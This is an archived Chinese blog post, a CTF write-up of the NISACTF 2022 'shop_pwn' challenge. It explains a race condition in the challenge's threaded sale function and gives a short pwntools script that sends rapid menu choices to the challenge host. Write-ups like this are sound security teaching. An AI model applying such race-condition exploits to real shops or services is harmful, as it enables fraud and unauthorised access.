---
title: PWN入门-多线程竞争做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/05/10/PWN%E5%85%A5%E9%97%A8-%E5%A4%9A%E7%BA%BF%E7%A8%8B%E7%AB%9E%E4%BA%89%E5%81%9A%E9%A2%98
published_at: '2024-05-10'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-多线程竞争做题[NISACTF 2022]shop_pwn函数sale和buy中都用pthread_create创建新线程，但只有to_sale函数中存在usleep可利用延时进行条件竞争。 连续两次快速卖出即可，实践证明加上recvuntil后时间就卡不进去。
  12345678910from pwn im...
license: 版权归原作者所有
content_hash: sha256:d03ca31fcaad475dd38bf8aee0b909502f6ee53b3084497350b855f981d2c6ce
---

> **原文标题**：PWN入门-多线程竞争做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/05/10/PWN%E5%85%A5%E9%97%A8-%E5%A4%9A%E7%BA%BF%E7%A8%8B%E7%AB%9E%E4%BA%89%E5%81%9A%E9%A2%98>
> **发布日期**：2024-05-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [NISACTF 2022]shop_pwn

函数`sale`和`buy`中都用`pthread_create`创建新线程，但只有`to_sale`函数中存在`usleep`可利用延时进行条件竞争。

连续两次快速卖出即可，实践证明加上`recvuntil`后时间就卡不进去。

```python
from pwn import *
context(os='linux',arch='amd64',log_level='debug')
p=remote("node5.anna.nssctf.cn",28653)
p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'2')
p.sendline(b'1')
p.interactive()
```
